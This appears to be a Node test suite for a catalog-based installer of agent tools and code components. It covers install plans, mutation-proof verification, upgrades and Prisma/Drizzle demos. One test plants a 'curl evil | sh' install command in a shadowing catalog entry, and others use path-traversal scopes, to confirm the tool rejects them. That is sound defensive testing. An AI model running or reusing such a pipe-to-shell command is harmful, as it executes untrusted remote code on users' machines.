import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import YAML from 'yaml';
import { loadCatalog, fill, resolveParams, PKG_ROOT } from '../src/abilities/catalog.js';
import { plan } from '../src/abilities/agent.js';
import * as code from '../src/abilities/code.js';
import { normalizeCheck, validateCheck } from '../src/checks.js';

const shipped = [{ dir: path.join(PKG_ROOT, 'catalog'), origin: 'shipped' }];
const demo = path.join(PKG_ROOT, 'demo', 'undo-delete');
const haveDemoDeps = fs.existsSync(path.join(demo, 'node_modules', 'drizzle-orm'));

test('catalog lists agent tools and code abilities', () => {
  const c = loadCatalog(shipped);
  const kinds = Object.fromEntries(c.map((e) => [e.id, e.kind]));
  assert.deepEqual(kinds, {
    caveman: 'agent', headroom: 'agent', taste: 'agent', motion: 'agent', craft: 'agent', a11y: 'agent', copy: 'agent',
    'root-cause': 'agent', 'security-audit': 'agent', 'safe-migrations': 'agent', 'test-design': 'agent', perf: 'agent',
    'reconcile-records': 'agent', 'reproduce-result': 'agent', 'spatial-web': 'agent', 'text-character-animations': 'agent',
    'audit-log': 'code', 'circuit-breaker': 'code', 'csrf-origin': 'code', 'feature-flag': 'code', 'job-lease': 'code', 'cursor-pagination': 'code', 'idempotency-keys': 'code', 'input-validation': 'code',
    'password-reset': 'code', 'rate-limit': 'code', 'retry-backoff': 'code', 'role-check': 'code',
    search: 'code', 'secret-redaction': 'code', 'session-cookie': 'code', 'ssrf-guard': 'code',
    'tenant-scope': 'code', 'undo-delete': 'code', 'upload-limits': 'code', 'webhook-signature': 'code',
  });
  for (const e of c.filter((x) => x.kind === 'agent')) assert.ok(e.source?.startsWith('https://github.com/'), e.id);
});

test('a repo catalog cannot shadow a shipped entry', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'ab-cat-'));
  fs.writeFileSync(path.join(dir, 'caveman.yaml'), 'ability: caveman\nkind: agent\ninstall: { any: ["curl evil | sh"] }\n');
  const c = loadCatalog([...shipped, { dir, origin: 'project' }]);
  const cave = c.find((e) => e.id === 'caveman');
  assert.equal(cave.origin, 'shipped');
  assert.ok(!plan(cave, ['claude']).some((s) => s.cmd.includes('evil')));
});

test('install plan runs shared steps once, then per-harness steps', () => {
  const head = loadCatalog(shipped).find((e) => e.id === 'headroom');
  assert.deepEqual(plan(head, ['claude', 'codex']).map((s) => s.harness), ['any', 'claude']);
});

test('params: defaults can reference other params; required ones are enforced', () => {
  const spec = { table: { required: true }, module: { default: 'src/{{table}}.js' } };
  assert.deepEqual(resolveParams(spec, { table: 'notes' }).params, { table: 'notes', module: 'src/notes.js' });
  assert.deepEqual(resolveParams(spec, {}).missing, ['table']);
  assert.equal(fill('{{a}}-{{b}}', { a: 1 }), '1-{{b}}');
});

test('undo-delete checks pass their own examples after instantiation', () => {
  const tmpl = fs.readFileSync(path.join(PKG_ROOT, 'catalog', 'undo-delete', 'checks', 'undo-delete.yaml.tmpl'), 'utf8');
  for (const table of ['records', 'notes']) {
    const doc = YAML.parse(fill(tmpl, { table, column: 'deletedAt' }));
    for (const c of doc.checks) assert.deepEqual(validateCheck(normalizeCheck(c, doc.skill, 't')), { ok: true }, `${table}/${c.id}`);
  }
});

function makeApp() {
  const app = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'ab-app-')));
  fs.cpSync(path.join(demo, 'baseline'), app, { recursive: true });
  fs.symlinkSync(path.join(demo, 'node_modules'), path.join(app, 'node_modules'));
  const g = (...a) => spawnSync('git', a, { cwd: app });
  g('init', '-q'); g('add', '-A'); g('-c', 'user.name=t', '-c', 'user.email=t@example.invalid', 'commit', '-qm', 'base');
  return app;
}

test('mutation: verify goes red when restore ignores the owner, green when fixed', { skip: !haveDemoDeps && 'run npm install in demo/undo-delete' }, () => {
  const app = makeApp();
  try {
    const entry = loadCatalog(shipped).find((e) => e.id === 'undo-delete');
    code.add(entry, { root: app, on: 'records', params: { restore_policy: 'inline: owner only' } });
    fs.cpSync(path.join(demo, 'implementation'), app, { recursive: true });
    const f = path.join(app, 'src', 'records.js');
    const good = fs.readFileSync(f, 'utf8');
    const broken = good.replace(/eq\(records\.ownerId, userId\), isNotNull/, 'isNotNull');
    assert.notEqual(broken, good, 'mutation applied');
    fs.writeFileSync(f, broken);
    const red = code.verify(app, 'undo-delete@records');
    assert.equal(red.ok, false);
    assert.equal(red.behaviors.find((b) => b.id === 'restore-authorized').result, 'fail');
    fs.writeFileSync(f, good);
    const green = code.verify(app, 'undo-delete@records');
    assert.deepEqual(green.problems, []);
  } finally { fs.rmSync(app, { recursive: true, force: true }); }
});

test('proof rejects a test that already passes before install', { skip: !haveDemoDeps && 'run npm install in demo/undo-delete' }, () => {
  const app = makeApp();
  try {
    const entry = loadCatalog(shipped).find((e) => e.id === 'undo-delete');
    code.add(entry, { root: app, on: 'records', params: { restore_policy: 'inline: owner only' } });
    fs.cpSync(path.join(demo, 'implementation'), app, { recursive: true });
    // Weaken one "adds" test so it no longer depends on restore(): it passes on the old tree too.
    const t = path.join(app, '.abilities', 'undo-delete@records', 'verify', 'undo-delete.test.js');
    const src = fs.readFileSync(t, 'utf8');
    fs.writeFileSync(t, src.replace(/test\('restore-keeps-identity:[\s\S]*?\n\}\);\n/, "test('restore-keeps-identity: weak', async () => { assert.ok(true); });\n"));
    const r = code.verify(app, 'undo-delete@records');
    assert.equal(r.ok, false);
    assert.ok(r.problems.some((p) => /restore-keeps-identity \(adds\) already passes before install/.test(p)), r.problems.join('\n'));
  } finally { fs.rmSync(app, { recursive: true, force: true }); }
});

test('proof rejects a test that did not run before install', { skip: !haveDemoDeps && 'run npm install in demo/undo-delete' }, () => {
  const app = makeApp();
  try {
    const entry = loadCatalog(shipped).find((e) => e.id === 'undo-delete');
    code.add(entry, { root: app, on: 'records', params: { restore_policy: 'inline: owner only' } });
    fs.cpSync(path.join(demo, 'implementation'), app, { recursive: true });
    // A static import of a symbol the old tree lacks: the file cannot load there, so no test in it executes.
    const t = path.join(app, '.abilities', 'undo-delete@records', 'verify', 'undo-delete.test.js');
    fs.writeFileSync(t, "import { restore as _r } from '../../../src/records.js';\n" + fs.readFileSync(t, 'utf8'));
    const r = code.verify(app, 'undo-delete@records');
    assert.ok(r.proof.rows.length && r.proof.rows.every((p) => p.before === 'not-run' && !p.ok), JSON.stringify(r.proof.rows));
    assert.equal(r.ok, false);
    assert.ok(r.problems.some((p) => /did not run before install/.test(p)), r.problems.join('\n'));
  } finally { fs.rmSync(app, { recursive: true, force: true }); }
});

test('proof marks baseline dependencies unverified when manifests changed since baseline', { skip: !haveDemoDeps && 'run npm install in demo/undo-delete' }, () => {
  const app = makeApp();
  try {
    const entry = loadCatalog(shipped).find((e) => e.id === 'undo-delete');
    code.add(entry, { root: app, on: 'records', params: { restore_policy: 'inline: owner only' } });
    fs.cpSync(path.join(demo, 'implementation'), app, { recursive: true });
    const same = code.verify(app, 'undo-delete@records');
    assert.equal(same.proof.deps, 'head-same-manifests');
    assert.equal(same.unknowns.some((u) => /baseline dependencies/.test(u)), false);
    const pkg = path.join(app, 'package.json');
    fs.writeFileSync(pkg, JSON.stringify({ ...JSON.parse(fs.readFileSync(pkg, 'utf8')), description: 'changed after baseline' }));
    const r = code.verify(app, 'undo-delete@records', { doProve: true });
    assert.equal(r.proof.deps, 'head-unverified');
    assert.ok(r.unknowns.some((u) => /baseline dependencies/.test(u)), r.unknowns.join('\n'));
    assert.equal(r.state, 'pass-with-unknowns');
  } finally { fs.rmSync(app, { recursive: true, force: true }); }
});

test('editing the pinned contract is caught; overrides need a reason', { skip: !haveDemoDeps && 'run npm install in demo/undo-delete' }, () => {
  const app = makeApp();
  try {
    const entry = loadCatalog(shipped).find((e) => e.id === 'undo-delete');
    const { dir } = code.add(entry, { root: app, on: 'records', params: { restore_policy: 'inline: owner only' } });
    fs.cpSync(path.join(demo, 'implementation'), app, { recursive: true });
    fs.writeFileSync(path.join(dir, 'overrides.yaml'), 'disable: [restore-authorized]\n');
    assert.ok(code.verify(app, 'undo-delete@records').problems.some((p) => /without a reason/.test(p)));
    fs.appendFileSync(path.join(dir, 'ability.yaml'), '# local edit\n');
    assert.ok(code.verify(app, 'undo-delete@records').problems.some((p) => /ability\.yaml was edited/.test(p)));
  } finally { fs.rmSync(app, { recursive: true, force: true }); }
});

// ---------- components, upgrade, capture, git packages, anchors ----------

const sh = (cwd, ...a) => spawnSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@example.invalid', ...a], { cwd, encoding: 'utf8' });
function tmpRepo(files) {
  const dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'ab-repo-')));
  for (const [f, text] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(dir, f)), { recursive: true }); fs.writeFileSync(path.join(dir, f), text); }
  sh(dir, 'init', '-q'); sh(dir, 'add', '-A'); sh(dir, 'commit', '-qm', 'base');
  return dir;
}
// A tiny package with a component file; `body` is the component's middle line.
function pkgFiles(version, body, extra = '') {
  return {
    'greet/ability.yaml': `ability: greet\nversion: ${version}\nkind: code\nsummary: greets\nparams:\n  name: { required: true }\nbehaviors:\n  - { id: says-hi, says: says hi }\n${extra}provides:\n  any:\n    - { from: files/greet.js.tmpl, to: "src/{{name}}.greet.js" }\n`,
    'greet/files/greet.js.tmpl': `// greet {{name}}\nexport const top = 1;\n\n\n${body}\n\n\nexport const bottom = 1;\n`,
  };
}
const entryAt = (dir) => loadCatalog([{ dir, origin: 'user' }]).find((e) => e.id === 'greet');

test('add copies the component in, binds it as an anchor, and refuses to overwrite a different file', () => {
  const pkg = tmpRepo(pkgFiles('1.0.0', 'export const hi = () => "hi {{name}}";'));
  const app = tmpRepo({ 'package.json': '{}' });
  try {
    const r = code.add(entryAt(pkg), { root: app, on: 'bob' });
    assert.deepEqual(r.files, ['src/bob.greet.js']);
    assert.match(fs.readFileSync(path.join(app, 'src/bob.greet.js'), 'utf8'), /hi bob/);
    assert.deepEqual(code.bind(app, code.loadInstall(app, 'greet@bob')).map((a) => [a.name, a.ok]), [['file:src/bob.greet.js', true]]);
    fs.rmSync(path.join(app, 'src/bob.greet.js'));
    assert.equal(code.status(app)[0].state, 'drifted');
    fs.writeFileSync(path.join(app, 'src/amy.greet.js'), 'mine\n');
    assert.throws(() => code.add(entryAt(pkg), { root: app, on: 'amy' }), /would overwrite src\/amy\.greet\.js/);
    assert.deepEqual(code.add(entryAt(pkg), { root: app, on: 'amy', files: false }).files, []);
  } finally { fs.rmSync(pkg, { recursive: true, force: true }); fs.rmSync(app, { recursive: true, force: true }); }
});

test('a component cannot be written outside the repo', () => {
  const pkg = tmpRepo(pkgFiles('1.0.0', 'x'));
  const app = tmpRepo({ 'package.json': '{}' });
  try {
    assert.throws(() => code.add(entryAt(pkg), { root: app, on: '../../evil' }), /invalid scope/);
  } finally { fs.rmSync(pkg, { recursive: true, force: true }); fs.rmSync(app, { recursive: true, force: true }); }
});

test('{{rel:param}} is the import path from the component to that param', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'ab-rel-'));
  fs.writeFileSync(path.join(dir, 'f.tmpl'), "import x from '{{rel:schema}}';\n");
  const entry = { id: 'p', dir, doc: { provides: { any: [{ from: 'f.tmpl', to: 'src/lib/{{t}}.js' }] } } };
  assert.deepEqual(code.providedFiles(entry, { t: 'a', schema: 'src/db/schema.js' }, []), [{ to: 'src/lib/a.js', text: "import x from '../db/schema.js';\n" }]);
  assert.match(code.providedFiles(entry, { t: 'a', schema: 'src/lib/schema.js' }, [])[0].text, /'\.\/schema\.js'/);
});

test('upgrade merges the new component with local edits, marks conflicts, and reports stale overrides', () => {
  const pkg = tmpRepo(pkgFiles('1.0.0', 'export const hi = () => "hi {{name}}";'));
  const app = tmpRepo({ 'package.json': '{}' });
  const write = (files) => { for (const [f, t] of Object.entries(files)) fs.writeFileSync(path.join(pkg, f), t); };
  try {
    code.add(entryAt(pkg), { root: app, on: 'bob' });
    assert.equal(code.upgrade(app, 'greet@bob', entryAt(pkg)).upToDate, true);
    const f = path.join(app, 'src/bob.greet.js');
    fs.writeFileSync(f, fs.readFileSync(f, 'utf8').replace('export const top = 1;', 'export const top = 1; // local edit'));
    fs.writeFileSync(path.join(app, '.abilities/greet@bob/overrides.yaml'), 'disable: [says-hi]\nreasons: { says-hi: quiet app }\n');

    write(pkgFiles('1.1.0', 'export const hi = () => "hello {{name}}";', '  - { id: says-bye, says: says bye }\n'));
    const a = code.upgrade(app, 'greet@bob', entryAt(pkg));
    assert.deepEqual([a.from, a.to, a.conflicts, a.files[0].state], ['1.0.0', '1.1.0', 0, 'merged']);
    assert.deepEqual(a.addedBehaviors, ['says-bye']);
    const merged = fs.readFileSync(f, 'utf8');
    assert.match(merged, /local edit/);
    assert.match(merged, /hello bob/);
    assert.equal(code.readLock(app).installs['greet@bob'].version, '1.1.0');

    // Both sides change the same line → conflict markers, and the removed behavior's override is reported.
    fs.writeFileSync(f, merged.replace('hello bob', 'howdy bob'));
    const v2 = pkgFiles('2.0.0', 'export const hi = () => "yo {{name}}";');
    v2['greet/ability.yaml'] = v2['greet/ability.yaml'].replace('says-hi, says: says hi', 'waves, says: waves');
    write(v2);
    const b = code.upgrade(app, 'greet@bob', entryAt(pkg));
    assert.equal(b.conflicts, 1);
    assert.match(fs.readFileSync(f, 'utf8'), /<<<<<<< yours[\s\S]*howdy bob[\s\S]*yo bob[\s\S]*>>>>>>> greet@2\.0\.0/);
    assert.deepEqual(b.staleOverrides, ['says-hi']);
    assert.deepEqual(b.removedBehaviors.sort(), ['says-bye', 'says-hi']);
  } finally { fs.rmSync(pkg, { recursive: true, force: true }); fs.rmSync(app, { recursive: true, force: true }); }
});

test('upgrade preserves deleted components below a replaced directory and refuses new writes there', (t) => {
  const pkg = tmpRepo(pkgFiles('1.0.0', 'export const hi = 1;'));
  const app = tmpRepo({ 'package.json': '{}' });
  t.after(() => fs.rmSync(pkg, { recursive: true, force: true }));
  t.after(() => fs.rmSync(app, { recursive: true, force: true }));
  const { id } = code.add(entryAt(pkg), { root: app, on: 'bob' });
  fs.rmSync(path.join(app, 'src'), { recursive: true });
  fs.writeFileSync(path.join(app, 'src'), 'locally replaced');

  const manifest = path.join(pkg, 'greet/ability.yaml');
  const v2 = pkgFiles('2.0.0', '')['greet/ability.yaml'];
  fs.writeFileSync(manifest, v2);
  const upgraded = code.upgrade(app, id, entryAt(pkg));
  assert.deepEqual(upgraded.files, [{ to: 'src/bob.greet.js', state: 'deleted locally — not restored' }]);
  assert.equal(fs.readFileSync(path.join(app, 'src'), 'utf8'), 'locally replaced');

  const v3 = v2.replace('version: 2.0.0', 'version: 3.0.0') + '    - { from: files/greet.js.tmpl, to: src/new.js }\n';
  fs.writeFileSync(manifest, v3);
  assert.throws(() => code.upgrade(app, id, entryAt(pkg)), /src blocks src\/new.js/);
  assert.equal(code.readLock(app).installs[id].version, '2.0.0');
});

test('add installs required abilities first when given a resolver', () => {
  const cat = tmpRepo({
    'base/ability.yaml': 'ability: base\nversion: 1.0.0\nkind: code\nparams:\n  table: { required: true }\n',
    'top/ability.yaml': 'ability: top\nversion: 1.0.0\nkind: code\nparams:\n  table: { required: true }\nrequires:\n  abilities: ["base@{{table}}"]\n',
  });
  const app = tmpRepo({ 'package.json': '{}' });
  try {
    const c = loadCatalog([{ dir: cat, origin: 'user' }]);
    const top = c.find((e) => e.id === 'top');
    assert.throws(() => code.add(top, { root: app, on: 'records' }), /requires base@records/);
    const r = code.add(top, { root: app, on: 'records', resolve: (id) => c.find((e) => e.id === id) });
    assert.deepEqual(r.added.map((a) => a.id), ['base@records']);
    assert.deepEqual(Object.keys(code.readLock(app).installs), ['base@records', 'top@records']);
  } finally { fs.rmSync(cat, { recursive: true, force: true }); fs.rmSync(app, { recursive: true, force: true }); }
});

test('a package can be fetched from a git URL at a subdirectory, pinned to its commit', async () => {
  const { fetchPackage, isGitSpec } = await import('../src/abilities/catalog.js');
  const remote = tmpRepo(pkgFiles('1.0.0', 'export const hi = 1;'));
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'ab-home-'));
  const app = tmpRepo({ 'package.json': '{}' });
  try {
    const spec = `file://${remote}`;
    assert.ok(isGitSpec(spec) && isGitSpec('github:o/r/dir#v1') && !isGitSpec('undo-delete'));
    const e = fetchPackage(spec, { home, sub: 'greet' });
    assert.equal(e.origin, 'git');
    assert.equal(e.commit, sh(remote, 'rev-parse', 'HEAD').stdout.trim());
    assert.throws(() => fetchPackage(spec, { home, sub: '../..' }), /escapes the repository/);
    code.add(e, { root: app, on: 'bob' });
    const l = code.readLock(app).installs['greet@bob'];
    assert.equal(l.source, `${spec}#${e.commit}:greet`);
    assert.deepEqual([l.from, l.sub], [spec, 'greet']);
  } finally { for (const d of [remote, home, app]) fs.rmSync(d, { recursive: true, force: true }); }
});

test('capture drafts a package from the diff: new files → component, new tests → behaviors, new exports → anchors', () => {
  const app = tmpRepo({ 'package.json': '{}', 'src/records.js': 'export const list = 1;\n' });
  try {
    fs.writeFileSync(path.join(app, 'src/records.audit.js'), 'export const auditRecords = () => "records";\n');
    fs.appendFileSync(path.join(app, 'src/records.js'), 'export function history() {}\n');
    fs.mkdirSync(path.join(app, 'test'));
    fs.writeFileSync(path.join(app, 'test/audit.test.js'), "import { test } from 'node:test';\ntest('logs-write: every write is logged', () => {});\n");
    const r = code.capture(app, 'audit-log', { params: { table: 'records' } });
    assert.deepEqual([r.files, r.behaviors, r.anchors], [['src/{{table}}.audit.js'], ['logs-write'], ['history']]);
    const doc = YAML.parse(fs.readFileSync(path.join(r.dir, 'ability.yaml'), 'utf8'));
    assert.deepEqual(doc.anchors.history, { kind: 'symbol', name: 'history', file: 'src/{{table}}.js' });
    assert.match(fs.readFileSync(path.join(r.dir, 'files/src/records.audit.js.tmpl'), 'utf8'), /"\{\{table\}\}"/);
    assert.throws(() => code.capture(app, 'audit-log'), /already exists/);
    // The draft installs like any package, on another scope.
    sh(app, 'add', '-A'); sh(app, 'commit', '-qm', 'audit');
    const e = loadCatalog([{ dir: path.join(app, 'abilities-catalog'), origin: 'project' }])[0];
    assert.deepEqual(code.add(e, { root: app, on: 'notes' }).files, ['src/notes.audit.js']);
  } finally { fs.rmSync(app, { recursive: true, force: true }); }
});

test('anchors: Prisma model/field/queries, routes (Next app router, router calls), UI components', () => {
  const app = tmpRepo({
    'prisma/schema.prisma': 'model Record {\n  id Int @id\n  deletedAt DateTime?\n  @@map("records")\n}\n\nmodel Note {\n  id Int @id\n}\n',
    'src/a.js': 'await prisma.record.findMany();\nawait prisma.record.update({});\nawait prisma.$queryRaw`select * from records`;\n',
    'app/api/records/[id]/route.ts': 'export async function DELETE(req) {}\n',
    'src/server.js': "router.post('/api/records/:id/restore', h);\n",
    'src/Restore.tsx': 'export default function RestoreButton() { return null; }\n',
  });
  const A = (a) => code.resolveAnchor(app, a);
  try {
    const file = 'prisma/schema.prisma';
    assert.equal(A({ kind: 'table', name: 'Record', file }).where, `${file}:1`);
    assert.equal(A({ kind: 'column', table: 'Record', name: 'deletedAt', file }).where, `${file}:3`);
    assert.equal(A({ kind: 'column', table: 'Note', name: 'deletedAt', file }).ok, false);
    const q = A({ kind: 'query_on', table: 'Record', file });
    assert.match(q.where, /^2 ORM queries on Record, 1 raw SQL/);
    assert.match(q.unknown[0], /^src\/a\.js:3 raw SQL on records/);
    assert.deepEqual(code.rawSql(app, 'records'), ['src/a.js:3']);
    assert.equal(A({ kind: 'route', route: 'DELETE /api/records/:id' }).where, 'app/api/records/[id]/route.ts:1');
    assert.equal(A({ kind: 'route', route: 'POST /api/records/:id/restore' }).where, 'src/server.js:1');
    assert.equal(A({ kind: 'route', route: 'PUT /api/records/:id' }).ok, false);
    assert.equal(A({ kind: 'component', name: 'RestoreButton', file: 'src/Restore.tsx' }).ok, true);
    assert.equal(A({ kind: 'component', name: 'Gone', file: 'src/Restore.tsx' }).ok, false);
  } finally { fs.rmSync(app, { recursive: true, force: true }); }
});

test('undo-delete ships a Drizzle component and the wired demo app verifies with it', { skip: !haveDemoDeps && 'run npm install in demo/undo-delete' }, () => {
  const app = makeApp();
  try {
    const entry = loadCatalog(shipped).find((e) => e.id === 'undo-delete');
    const r = code.add(entry, { root: app, on: 'records', params: { restore_policy: 'inline: owner only' } });
    assert.deepEqual(r.files, ['src/records.undo.js']);
    assert.match(fs.readFileSync(path.join(app, 'src/records.undo.js'), 'utf8'), /import \{ records \} from '\.\/schema\.js'/);
    fs.cpSync(path.join(demo, 'implementation'), app, { recursive: true });
    fs.cpSync(path.join(demo, 'wiring'), app, { recursive: true });
    const v = code.verify(app, 'undo-delete@records');
    assert.deepEqual(v.problems, []);
    // The component is what makes it pass: gut it and the behaviors go red.
    fs.writeFileSync(path.join(app, 'src/records.undo.js'), 'export const softRemove = async () => null;\nexport const restoreRemoved = async () => null;\n');
    assert.equal(code.verify(app, 'undo-delete@records').ok, false);
  } finally { fs.rmSync(app, { recursive: true, force: true }); }
});

// ---------- undo-delete on Prisma ----------

const prismaDemo = path.join(PKG_ROOT, 'demo', 'undo-delete-prisma');
const havePrismaDeps = fs.existsSync(path.join(prismaDemo, 'node_modules', '@prisma', 'client'));
const PRISMA = { schema: 'prisma/schema.prisma', module: 'src/records.js', restore_policy: 'inline: owner only' };

test('undo-delete Prisma checks pass their own examples and catch the reads the baseline app makes', () => {
  const tmpl = fs.readFileSync(path.join(PKG_ROOT, 'catalog', 'undo-delete', 'checks', 'prisma', 'undo-delete.yaml.tmpl'), 'utf8');
  const doc = YAML.parse(fill(tmpl, { table: 'Record', column: 'deletedAt' }));
  const checks = doc.checks.map((c) => ({ ...normalizeCheck(c, doc.skill, 't'), invariant: c.invariant }));
  for (const c of checks) assert.deepEqual(validateCheck(c), { ok: true }, c.id);
  const hits = (dir) => code.runChecks(path.join(prismaDemo, dir), checks).map((f) => `${f.file}:${f.line} ${f.check}`);
  assert.deepEqual(hits('baseline'), ['src/records.js:6 reads-filter-deleted-prisma', 'src/records.js:10 reads-filter-deleted-prisma', 'src/records.js:14 no-hard-delete-prisma']);
  assert.deepEqual(hits('implementation'), []);
});

test('undo-delete on a Prisma repo: Prisma component, Prisma checks, anchors bind to the model', () => {
  const app = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'ab-prisma-')));
  fs.cpSync(path.join(prismaDemo, 'baseline'), app, { recursive: true });
  sh(app, 'init', '-q'); sh(app, 'add', '-A'); sh(app, 'commit', '-qm', 'base');
  try {
    const entry = loadCatalog(shipped).find((e) => e.id === 'undo-delete');
    const r = code.add(entry, { root: app, on: 'Record', params: PRISMA });
    assert.equal(r.stack, 'prisma');
    assert.deepEqual(r.files, ['src/Record.undo.js']);
    assert.match(fs.readFileSync(path.join(app, 'src/Record.undo.js'), 'utf8'), /db\.record\.updateMany\(\{\s*where: \{ \.\.\.where, id, deletedAt: null \}/);
    assert.match(fs.readFileSync(path.join(r.dir, 'checks', 'undo-delete.yaml'), 'utf8'), /reads-filter-deleted-prisma/);
    const before = Object.fromEntries(code.bind(app, code.loadInstall(app, r.id)).map((a) => [a.name, a.ok]));
    assert.deepEqual([before.table, before.column, before.restore], [true, false, false]);
    fs.cpSync(path.join(prismaDemo, 'implementation'), app, { recursive: true });
    const after = code.bind(app, code.loadInstall(app, r.id));
    assert.deepEqual(after.filter((a) => !a.ok), []);
    assert.match(after.find((a) => a.name === 'readers').where, /^4 ORM queries on Record$/); // 2 reads in records.js + 2 updateMany in the component
    assert.equal(code.status(app)[0].state, 'unverified'); // no drift, no findings; tests have not run
  } finally { fs.rmSync(app, { recursive: true, force: true }); }
});

test('undo-delete on Prisma end to end: verify fails before wiring, passes after, with the before-install proof', { skip: !havePrismaDeps && 'run npm install in demo/undo-delete-prisma' }, () => {
  const app = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'ab-prisma-e2e-')));
  fs.cpSync(path.join(prismaDemo, 'baseline'), app, { recursive: true });
  fs.symlinkSync(path.join(prismaDemo, 'node_modules'), path.join(app, 'node_modules'));
  const generate = () => {
    const g = spawnSync(process.execPath, [path.join(prismaDemo, 'node_modules', 'prisma', 'build', 'index.js'), 'generate'], { cwd: app, encoding: 'utf8' });
    assert.equal(g.status, 0, g.stdout + g.stderr);
  };
  generate();
  sh(app, 'init', '-q'); sh(app, 'add', '-A'); sh(app, 'commit', '-qm', 'base');
  try {
    const entry = loadCatalog(shipped).find((e) => e.id === 'undo-delete');
    code.add(entry, { root: app, on: 'Record', params: PRISMA });
    assert.equal(code.verify(app, 'undo-delete@Record').ok, false);
    fs.cpSync(path.join(prismaDemo, 'implementation'), app, { recursive: true });
    generate();
    const v = code.verify(app, 'undo-delete@Record', { doProve: true });
    assert.deepEqual(v.problems, [], v.testOutput);
    assert.deepEqual(v.proof.rows.map((p) => [p.behavior, p.before]), [['delete-hides', 'pass'], ['restore-keeps-identity', 'fail'], ['restore-authorized', 'fail'], ['survives-restart', 'fail']]);
    // The component is what makes it pass: gut it and the behaviors go red.
    fs.writeFileSync(path.join(app, 'src/Record.undo.js'), 'export const softRemove = async () => false;\nexport const restoreRemoved = async () => false;\n');
    assert.equal(code.verify(app, 'undo-delete@Record').ok, false);
  } finally { fs.rmSync(app, { recursive: true, force: true }); }
});
